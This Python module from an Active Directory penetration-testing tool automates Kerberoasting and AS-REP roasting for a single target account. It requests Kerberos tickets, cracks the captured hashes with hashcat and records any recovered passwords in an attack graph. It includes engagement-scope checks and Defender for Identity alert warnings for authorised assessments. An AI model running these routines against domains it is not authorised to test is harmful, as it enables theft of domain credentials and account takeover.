"""Per-user Kerberoast/ASREPRoast execution helpers.

These helpers are designed for attack-path execution, where we want to:
- target a specific user (from an attack path step)
- avoid the interactive "recommended/all/specific" roasting UX
- reuse existing cracking + attack_graph updates

The regular interactive CLI commands (`kerberoast`, `asreproast`) remain unchanged.
"""

from __future__ import annotations

from dataclasses import dataclass
from pathlib import Path
from typing import Any
import os

from adscan_internal import (
    print_error,
    print_info,
    print_info_debug,
    print_warning,
    telemetry,
)
from adscan_internal.cli.ace_step_execution import set_last_execution_outcome
from adscan_internal.cli import cracking as cracking_cli
from adscan_internal.models.domain import resolve_dc_ip
from adscan_internal.path_utils import get_adscan_home
from adscan_internal.rich_output import mark_sensitive
from adscan_internal.services import EnumerationService
from adscan_internal.services.attack_graph_service import (
    update_roast_entry_edge_status,
    upsert_roast_entry_edge,
)
from adscan_internal.workspaces import domain_relpath, domain_subpath
from adscan_internal.services.credential_testing_state import roast_reason_code
from adscan_internal.services.step_credential_products import step_products_scope
from adscan_core.rich_output import print_exception


@dataclass(frozen=True)
class _RoastRealm:
    """Resolved realm split for a (possibly cross-forest) roast.

    ``auth_domain`` is the realm the authenticating credential belongs to; it is
    the ``domain`` positional the caller already passes. ``roast_domain`` is the
    realm the TARGET user actually lives in (where the SPN / DONT_REQUIRE_PREAUTH
    account is, and where its recovered credential belongs). ``pdc`` is the KDC of
    ``roast_domain`` — resolved via the ``resolve_dc_ip`` SSOT, never a hand-rolled
    ``.get("pdc")`` chain. In the common single-domain case the two realms coincide
    and ``pdc`` is the auth domain's KDC, byte-identical to the prior behaviour.
    """

    auth_domain: str
    roast_domain: str
    pdc: str
    cross_realm: bool


def _resolve_roast_realm(
    shell: Any, *, auth_domain: str, target_domain: str | None
) -> _RoastRealm | None:
    """Resolve where a roast should authenticate vs where it should run.

    Returns ``None`` when a cross-forest target domain was requested but ADscan
    never collected it (no ``domains_data`` entry) or its DC cannot be resolved —
    the caller must then record an honest "target domain not collected" outcome
    rather than silently roasting the wrong (auth) domain.
    """
    auth_domain = str(auth_domain or "").strip()
    requested = str(target_domain or "").strip()
    domains_data = getattr(shell, "domains_data", None)
    if not isinstance(domains_data, dict):
        domains_data = {}

    # Same-domain (default / single-forest): byte-identical to the prior direct
    # ``domains_data[domain]["pdc"]`` read (resolve_dc_ip's first fallback is pdc).
    if not requested or requested.lower() == auth_domain.lower():
        auth_data = domains_data.get(auth_domain)
        pdc = (
            resolve_dc_ip(auth_data) if isinstance(auth_data, dict) else None
        ) or ""
        return _RoastRealm(
            auth_domain=auth_domain,
            roast_domain=auth_domain,
            pdc=str(pdc),
            cross_realm=False,
        )

    # Cross-forest: the target user's realm must have been collected AND its DC
    # must resolve, or we cannot honestly roast it.
    target_data = None
    for candidate_domain, candidate_data in domains_data.items():
        if (
            isinstance(candidate_domain, str)
            and candidate_domain.lower() == requested.lower()
            and isinstance(candidate_data, dict)
        ):
            requested = candidate_domain  # preserve stored casing
            target_data = candidate_data
            break
    if target_data is None:
        return None
    target_pdc = str(resolve_dc_ip(target_data) or "").strip()
    if not target_pdc:
        return None
    return _RoastRealm(
        auth_domain=auth_domain,
        roast_domain=requested,
        pdc=target_pdc,
        cross_realm=True,
    )


@dataclass(frozen=True)
class _AuthCredential:
    username: str
    secret: str
    is_hash: bool


def _resolve_roast_auth_credential(
    shell: Any,
    domain: str,
    *,
    auth_username: str | None = None,
    auth_secret: str | None = None,
) -> _AuthCredential | None:
    """Resolve the NAMED principal a Kerberoast authenticates as.

    Kerberoasting needs any authenticated principal, but WHICH one is never left
    to chance: a stored credential picked arbitrarily may be a stale secret for
    a privileged account, and sending it is a failed logon toward that account's
    lockout. The caller names the principal (the attack step's executing actor,
    or the account that just wrote the SPN); otherwise the domain's configured
    assessment account is used. Both resolve through the pairing SSOT
    :func:`resolve_principal_credential`, so the secret always belongs to the
    username it travels with.

    Returns:
        The credential, or ``None`` when no named principal holds a secret.
    """
    from adscan_internal.services.credential_routing import (  # noqa: PLC0415
        looks_like_ntlm_hash,
    )
    from adscan_internal.services.credential_store_service import (  # noqa: PLC0415
        resolve_principal_credential,
    )

    resolved = resolve_principal_credential(
        getattr(shell, "domains_data", None) or {},
        domain=domain,
        username=auth_username or None,
        secret=auth_secret if auth_username else None,
    )
    if resolved is None or not resolved.username:
        return None
    secret = str(resolved.secret or "").strip()
    if not secret:
        return None
    return _AuthCredential(
        username=resolved.username,
        secret=secret,
        is_hash=looks_like_ntlm_hash(secret),
    )


def _crack_recovered_secret(products: Any, domain: str, username: str) -> str:
    """The password THIS roast's crack recovered for ``username`` (``""`` if none).

    Read from the step window the crack-outcome seam writes into
    (``services/step_credential_products``), never from the credential store:
    after a replication the store holds every account's hash, so "a credential
    is stored" says nothing about whether this crack recovered the password.
    """
    from adscan_internal.services.step_credential_products import (  # noqa: PLC0415
        SOURCE_CRACK,
    )

    return products.secret(domain, username, source=SOURCE_CRACK)


def _record_user_credential_outcome(
    shell: Any,
    *,
    domain: str,
    target_user: str,
    credential: str,
) -> None:
    """Hand the password this roast's crack recovered to the follow-up."""
    marked_user = mark_sensitive(target_user, "user")
    marked_domain = mark_sensitive(domain, "domain")
    if not credential:
        return
    set_last_execution_outcome(
        shell,
        {
            "key": "user_credential_obtained",
            "domain": domain,
            "target_domain": domain,
            "compromised_user": target_user,
            "credential": credential,
            # A cracked roast hash is always a cleartext password.
            "credential_type": "password",
        },
    )
    print_info_debug(
        "[roasting-exec] recorded credential outcome after roasting: "
        f"user={marked_user} domain={marked_domain} type=password"
    )


def _stamp_roast_crack_outcome(
    shell: Any,
    *,
    domain: str,
    roast_type: str,
    target_user: str,
    recovered: bool,
) -> None:
    """Record the roast edge's final two-level outcome after the crack attempt.

    A captured-but-not-cracked roast is the case this exists for: the roaster ran
    and ADscan HOLDS the hash, so the edge must read ``attempted`` with the
    structured reason ``crack_failed`` ("we executed, the offline crack did not
    land"), NEVER the collector default ``discovered`` (indistinguishable from a
    never-touched account) which would render as a ``theoretical`` edge. The
    recovered case needs no stamp here: the cracking flow already transitioned
    the edge to ``success`` and stored the credential.
    """
    if recovered:
        return
    from adscan_core.reporting.attack_step_reason_codes import ReasonCode  # noqa: PLC0415
    from adscan_internal.services.cracking.crack_outcome import (  # noqa: PLC0415
        background_crack_pending,
    )

    if background_crack_pending(shell, target_user):
        # The crack was handed to a background job: the edge already reads
        # ``attempted`` (we executed the roast, we hold the hash), and the job's
        # result settles it through the crack-outcome seam when it finishes.
        # Stamping ``crack_failed`` now would say the password held before the
        # crack has run.
        update_roast_entry_edge_status(
            shell,
            domain,
            roast_type=roast_type,
            username=target_user,
            status="attempted",
            reason_code=ReasonCode.CRACK_PENDING.value,
        )
        return
    try:
        update_roast_entry_edge_status(
            shell,
            domain,
            roast_type=roast_type,
            username=target_user,
            status="attempted",
            # A pass cut at its time budget is "tested in part", never "held".
            reason_code=roast_reason_code(shell, domain, target_user),
        )
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)


def _ensure_cracking_dir(shell: Any, domain: str) -> tuple[str, str]:
    workspace_cwd = shell._get_workspace_cwd()
    cracking_dir = getattr(shell, "cracking_dir", "cracking")
    rel = domain_relpath(shell.domains_dir, domain, cracking_dir)
    abs_path = domain_subpath(workspace_cwd, shell.domains_dir, domain, cracking_dir)
    os.makedirs(abs_path, exist_ok=True)
    return rel, abs_path


def _resolve_workspace_dir(shell: Any) -> str:
    """Return the active workspace directory for roasting helpers.

    Some unit-test shells only expose `_get_workspace_cwd()` and do not define
    `current_workspace_dir`. Runtime shells usually expose both. This helper
    keeps the Impacket context tolerant to either shape.
    """
    workspace_dir = str(getattr(shell, "current_workspace_dir", "") or "").strip()
    if workspace_dir:
        return workspace_dir
    return str(shell._get_workspace_cwd())


def _normalize_hashes_file_for_hashcat(
    *,
    hashes_file_abs: str,
    target_user: str,
    mode: str,
) -> str:
    """Materialise the native roaster output into a hashcat-parseable file.

    The native roaster writes one raw ``$krb5...`` hash per discovered SPN-bearing
    user into the same file. The cracking pipeline runs hashcat with ``--username``,
    so every line must be a ``<username>:<hash>`` shape the mode can parse.

    This is a thin wrapper around the single-source-of-truth writer
    ``cracking.write_crack_hashfile`` so the roasting path can never diverge from
    the canonical, ``--username``-safe materialisation used everywhere else. The
    SSOT writer is multi-line-aware (ALL captured hashes are kept, not just the
    first), de-duplicates, sanitises the username field, and extracts the embedded
    principal per-hash for the prepend.

    Args:
        hashes_file_abs: Absolute path to the (possibly raw) hashes file.
        target_user: Username to prefer as the prepend when a line carries no
            extractable embedded principal (the caller knows the real account).
        mode: hashcat mode string (``"13100"`` for Kerberoast TGS-REP, ``"18200"``
            for AS-REP Roast).

    Returns:
        Absolute path to the hashcat-ready file (may be the original path when
        nothing needed materialising / on error).
    """
    if not os.path.exists(hashes_file_abs):
        return hashes_file_abs

    try:
        raw = Path(hashes_file_abs).read_text(encoding="utf-8", errors="ignore")
    except OSError:
        return hashes_file_abs

    lines = [ln.strip() for ln in raw.splitlines() if ln.strip()]
    if not lines:
        return hashes_file_abs

    # Route every captured hash through the SSOT writer. The native roaster may
    # write one hash per discovered SPN/pre-auth user into the same file, so the
    # username MUST be resolved per-line, not forced to a single target_user. The
    # SSOT writer prefers the SUPPLIED username when present; passing it for every
    # line would mislabel a multi-user file. So we supply target_user ONLY when a
    # line carries no extractable embedded principal, and pass None otherwise so
    # the writer extracts the correct account from each hash.
    pairs: list[tuple[str | None, str]] = []
    for line in lines:
        embedded = cracking_cli.extract_embedded_username(line, mode=mode)
        supplied = None if embedded else (target_user or None)
        pairs.append((supplied, line))
    normalized_path = f"{hashes_file_abs}.hashcat"
    try:
        written = cracking_cli.write_crack_hashfile(normalized_path, pairs, mode=mode)
    except OSError:
        return hashes_file_abs

    if not written:
        print_info_debug(
            "[roasting-exec] no Kerberos roast hashes materialised for hashcat: "
            f"file={mark_sensitive(hashes_file_abs, 'path')} lines={len(lines)}"
        )
        return hashes_file_abs

    print_info_debug(
        "[roasting-exec] materialised Kerberos roast hash file for hashcat via SSOT: "
        f"source={mark_sensitive(hashes_file_abs, 'path')} "
        f"target={mark_sensitive(normalized_path, 'path')} "
        f"mode={mode} input_lines={len(lines)} written_lines={written}"
    )
    return normalized_path


def _roast_target_outside_scope(
    shell: Any, *, technique: str, domain: str, target_user: str
) -> bool:
    """True (after refusing it) when the engagement scope excludes the roast target.

    These runners are reachable outside the attack-path loop, so they ask the
    scope SSOT themselves: no ticket is requested for an account the client
    excluded, no roast edge is written for it, and the refusal is recorded once
    with the shared reason (``refuse_outside_scope``).
    """
    from adscan_internal.services.engagement_scope import (  # noqa: PLC0415
        refuse_outside_scope,
    )
    from adscan_internal.services.engagement_scope_principals import (  # noqa: PLC0415
        account_scope_refusal,
        prepare_accounts_for_scope,
    )

    # One account the runner was asked to roast: told to the session, then judged.
    prepare_accounts_for_scope(shell, [target_user], domain=domain)
    verdict = account_scope_refusal(shell, principal=target_user, domain=domain)
    if verdict is None:
        return False
    refuse_outside_scope(
        shell,
        relation=technique,
        out_domain="",
        surface="roasting",
        to_label=target_user,
        asset_verdict=verdict,
    )
    return True


def run_kerberoast_for_user(
    shell: Any,
    domain: str,
    *,
    target_user: str,
    target_domain: str | None = None,
    wordlists_dir: str | None = None,
    auth_username: str | None = None,
    auth_secret: str | None = None,
) -> bool:
    """Run Kerberoasting for a single target user and crack the result.

    Args:
        shell: The active pentest shell.
        domain: The AUTH domain — the realm the authenticating credential belongs
            to. In a same-forest path this is also where the target user lives.
        target_user: sAMAccountName of the user to roast.
        target_domain: The realm the TARGET user actually lives in, for
            cross-forest attack paths where the target lives in a trusted domain
            different from ``domain``. Defaults to ``domain`` (same-forest), which
            is byte-identical to the prior behaviour. When it differs, the roast
            runs against the target realm's DC while authenticating with the
            ``domain`` credential over the trust.
        auth_username: The principal that authenticates the TGS requests (the
            step's executing actor). Defaults to the domain's configured
            assessment account; never an arbitrary stored credential.
        auth_secret: That principal's secret when the caller holds it; resolved
            from the credential store otherwise.

    Returns:
        True if THIS attempt's crack recovered the target's password, False
        otherwise (a credential already stored for the account does not count).
    """
    target_user = str(target_user or "").strip()
    if not target_user:
        print_warning("Kerberoast target user is missing.")
        return False

    realm = _resolve_roast_realm(shell, auth_domain=domain, target_domain=target_domain)
    if realm is None:
        marked_target_domain = mark_sensitive(str(target_domain or ""), "domain")
        print_warning(
            f"Cannot Kerberoast {mark_sensitive(target_user, 'user')}: its domain "
            f"{marked_target_domain} was not collected (no DC resolved). "
            "Cross-domain roast not attempted."
        )
        return False
    roast_domain = realm.roast_domain
    if _roast_target_outside_scope(
        shell, technique="Kerberoasting", domain=roast_domain, target_user=target_user
    ):
        return False

    auth = _resolve_roast_auth_credential(
        shell, domain, auth_username=auth_username, auth_secret=auth_secret
    )
    if not auth:
        marked_domain = mark_sensitive(domain, "domain")
        print_warning(
            f"Cannot Kerberoast without an authenticated domain credential. Domain: {marked_domain}"
        )
        return False

    print_warning(
        "Kerberoasting requests RC4 tickets (etype 23) — preferred for offline cracking speed. "
        "Microsoft Defender for Identity generates alert 'Kerberoasting attack suspected' "
        "(Event 4769, Ticket Encryption Type 0x17). Document as expected engagement noise."
    )
    if realm.cross_realm:
        print_info_debug(
            "[roasting-exec] cross-forest Kerberoast: "
            f"auth_domain={mark_sensitive(domain, 'domain')} "
            f"target_domain={mark_sensitive(roast_domain, 'domain')} "
            f"kdc={mark_sensitive(realm.pdc, 'ip')}"
        )

    upsert_roast_entry_edge(
        shell,
        roast_domain,
        roast_type="kerberoast",
        username=target_user,
        status="discovered",
    )

    _, cracking_abs_dir = _ensure_cracking_dir(shell, roast_domain)
    safe_suffix = target_user.replace("/", "_").replace("\\", "_").replace(" ", "_")
    hashes_file_abs = str(Path(cracking_abs_dir) / f"hashes.kerberoast.{safe_suffix}")
    usersfile_abs = str(Path(cracking_abs_dir) / f"users.kerberoast.{safe_suffix}.txt")
    try:
        Path(usersfile_abs).write_text(f"{target_user}\n", encoding="utf-8")
    except OSError as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        marked_path = mark_sensitive(usersfile_abs, "path")
        print_error(f"Failed to write users file for Kerberoast: {marked_path}")
        return False

    from adscan_internal.services.cracking.context_account_crack import (  # noqa: PLC0415
        make_identifier_sink,
    )

    enum_service = EnumerationService(license_mode=shell._get_license_mode_enum())

    try:
        enum_service.kerberos.kerberoast(
            domain=roast_domain,
            pdc=realm.pdc,
            username=auth.username,
            password=None if auth.is_hash else auth.secret,
            hashes=auth.secret if auth.is_hash else None,
            auth_domain=domain,
            output_file=Path(hashes_file_abs),
            usersfile=Path(usersfile_abs),
            workspace_dir=_resolve_workspace_dir(shell),
            domains_data=getattr(shell, "domains_data", {}),
            sync_clock=getattr(shell, "sync_clock_with_pdc", None),
            scan_id=None,
            identifier_sink=make_identifier_sink(shell, roast_domain),
        )
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        marked_user = mark_sensitive(target_user, "user")
        print_error(f"Kerberoast failed for {marked_user}.")
        return False

    # Guard on NON-EMPTINESS, not mere file presence: a zero-hash roast must
    # never launch hashcat (an empty/absent hashfile -> "hashfile is empty or
    # corrupt", RC 255) nor enter the "crack with another wordlist?" re-prompt.
    if cracking_cli._count_hashes_in_file(hashes_file_abs) <= 0:
        marked_user = mark_sensitive(target_user, "user")
        print_warning(f"No Kerberoast hashes produced for {marked_user}.")
        return False

    hashes_file_for_cracking = _normalize_hashes_file_for_hashcat(
        hashes_file_abs=hashes_file_abs,
        target_user=target_user,
        mode="13100",
    )
    print_info_debug(
        "[roasting-exec] Kerberoast cracking input prepared: "
        f"user={mark_sensitive(target_user, 'user')} "
        f"raw_file={mark_sensitive(hashes_file_abs, 'path')} "
        f"cracking_file={mark_sensitive(hashes_file_for_cracking, 'path')}"
    )

    if not wordlists_dir:
        wordlists_dir = str(get_adscan_home() / "wordlists")

    # Crack (non-interactive default = rockyou).
    print_info(
        f"Attempting to crack Kerberoast hash for {mark_sensitive(target_user, 'user')}..."
    )
    # The step's status is whether THIS crack recovered the password, never
    # whether a credential for the account is already stored.
    with step_products_scope(shell) as products:
        cracking_cli.run_cracking(
            shell,
            hash_type="kerberoast",
            domain=roast_domain,
            hash_file=hashes_file_for_cracking,
            wordlists_dir=wordlists_dir,
            failed=False,
        )
    cracked = _crack_recovered_secret(products, roast_domain, target_user)
    recovered = bool(cracked)
    if recovered:
        _record_user_credential_outcome(
            shell, domain=roast_domain, target_user=target_user, credential=cracked
        )
    _stamp_roast_crack_outcome(
        shell,
        domain=roast_domain,
        roast_type="kerberoast",
        target_user=target_user,
        recovered=recovered,
    )
    return recovered


def run_asreproast_for_user(
    shell: Any,
    domain: str,
    *,
    target_user: str,
    target_domain: str | None = None,
    wordlists_dir: str | None = None,
) -> bool:
    """Run ASREPRoasting for a single target user and crack the result.

    Args:
        shell: The active pentest shell.
        domain: The AUTH domain — the realm the operation runs from. In a
            same-forest path this is also where the target user lives.
        target_user: sAMAccountName of the user to roast.
        target_domain: The realm the TARGET user actually lives in, for
            cross-forest attack paths where the target lives in a trusted domain
            different from ``domain``. Defaults to ``domain`` (same-forest), which
            is byte-identical to the prior behaviour. When it differs, the AS-REQ
            is issued against the target realm's DC.

    Returns:
        True if THIS attempt's crack recovered the target's password, False
        otherwise (a credential already stored for the account does not count).
    """
    target_user = str(target_user or "").strip()
    if not target_user:
        print_warning("ASREPRoast target user is missing.")
        return False

    realm = _resolve_roast_realm(shell, auth_domain=domain, target_domain=target_domain)
    if realm is None:
        marked_target_domain = mark_sensitive(str(target_domain or ""), "domain")
        print_warning(
            f"Cannot ASREPRoast {mark_sensitive(target_user, 'user')}: its domain "
            f"{marked_target_domain} was not collected (no DC resolved). "
            "Cross-domain roast not attempted."
        )
        return False
    roast_domain = realm.roast_domain
    if _roast_target_outside_scope(
        shell, technique="ASREPRoasting", domain=roast_domain, target_user=target_user
    ):
        return False

    print_warning(
        "AS-REP Roasting requests pre-auth disabled TGTs. "
        "Microsoft Defender for Identity generates alert 'AS-REP Roasting attack suspected' "
        "(Event 4768, Pre-Authentication Type 0). Document as expected engagement noise."
    )
    if realm.cross_realm:
        print_info_debug(
            "[roasting-exec] cross-forest ASREPRoast: "
            f"auth_domain={mark_sensitive(domain, 'domain')} "
            f"target_domain={mark_sensitive(roast_domain, 'domain')} "
            f"kdc={mark_sensitive(realm.pdc, 'ip')}"
        )

    upsert_roast_entry_edge(
        shell,
        roast_domain,
        roast_type="asreproast",
        username=target_user,
        status="discovered",
    )

    _, cracking_abs_dir = _ensure_cracking_dir(shell, roast_domain)
    safe_suffix = target_user.replace("/", "_").replace("\\", "_").replace(" ", "_")
    hashes_file_abs = str(Path(cracking_abs_dir) / f"hashes.asreproast.{safe_suffix}")
    usersfile_abs = str(Path(cracking_abs_dir) / f"users.asreproast.{safe_suffix}.txt")
    try:
        Path(usersfile_abs).write_text(f"{target_user}\n", encoding="utf-8")
    except OSError as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        marked_path = mark_sensitive(usersfile_abs, "path")
        print_error(f"Failed to write users file for ASREPRoast: {marked_path}")
        return False

    enum_service = EnumerationService(license_mode=shell._get_license_mode_enum())

    try:
        enum_service.kerberos.asreproast(
            domain=roast_domain,
            pdc=realm.pdc,
            usersfile=Path(usersfile_abs),
            output_file=Path(hashes_file_abs),
            workspace_dir=_resolve_workspace_dir(shell),
            domains_data=getattr(shell, "domains_data", {}),
            sync_clock=getattr(shell, "sync_clock_with_pdc", None),
            scan_id=None,
        )
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        marked_user = mark_sensitive(target_user, "user")
        print_error(f"ASREPRoast failed for {marked_user}.")
        return False

    # Guard on NON-EMPTINESS, not mere file presence: a zero-hash roast must
    # never launch hashcat (an empty/absent hashfile -> "hashfile is empty or
    # corrupt", RC 255) nor enter the "crack with another wordlist?" re-prompt.
    if cracking_cli._count_hashes_in_file(hashes_file_abs) <= 0:
        marked_user = mark_sensitive(target_user, "user")
        print_warning(f"No ASREPRoast hashes produced for {marked_user}.")
        return False

    hashes_file_for_cracking = _normalize_hashes_file_for_hashcat(
        hashes_file_abs=hashes_file_abs,
        target_user=target_user,
        mode="18200",
    )
    print_info_debug(
        "[roasting-exec] ASREPRoast cracking input prepared: "
        f"user={mark_sensitive(target_user, 'user')} "
        f"raw_file={mark_sensitive(hashes_file_abs, 'path')} "
        f"cracking_file={mark_sensitive(hashes_file_for_cracking, 'path')}"
    )

    if not wordlists_dir:
        wordlists_dir = str(get_adscan_home() / "wordlists")

    print_info(
        f"Attempting to crack ASREPRoast hash for {mark_sensitive(target_user, 'user')}..."
    )
    # The step's status is whether THIS crack recovered the password, never
    # whether a credential for the account is already stored.
    with step_products_scope(shell) as products:
        cracking_cli.run_cracking(
            shell,
            hash_type="asreproast",
            domain=roast_domain,
            hash_file=hashes_file_for_cracking,
            wordlists_dir=wordlists_dir,
            failed=False,
        )
    cracked = _crack_recovered_secret(products, roast_domain, target_user)
    recovered = bool(cracked)
    if recovered:
        _record_user_credential_outcome(
            shell, domain=roast_domain, target_user=target_user, credential=cracked
        )
    _stamp_roast_crack_outcome(
        shell,
        domain=roast_domain,
        roast_type="asreproast",
        target_user=target_user,
        recovered=recovered,
    )
    return recovered
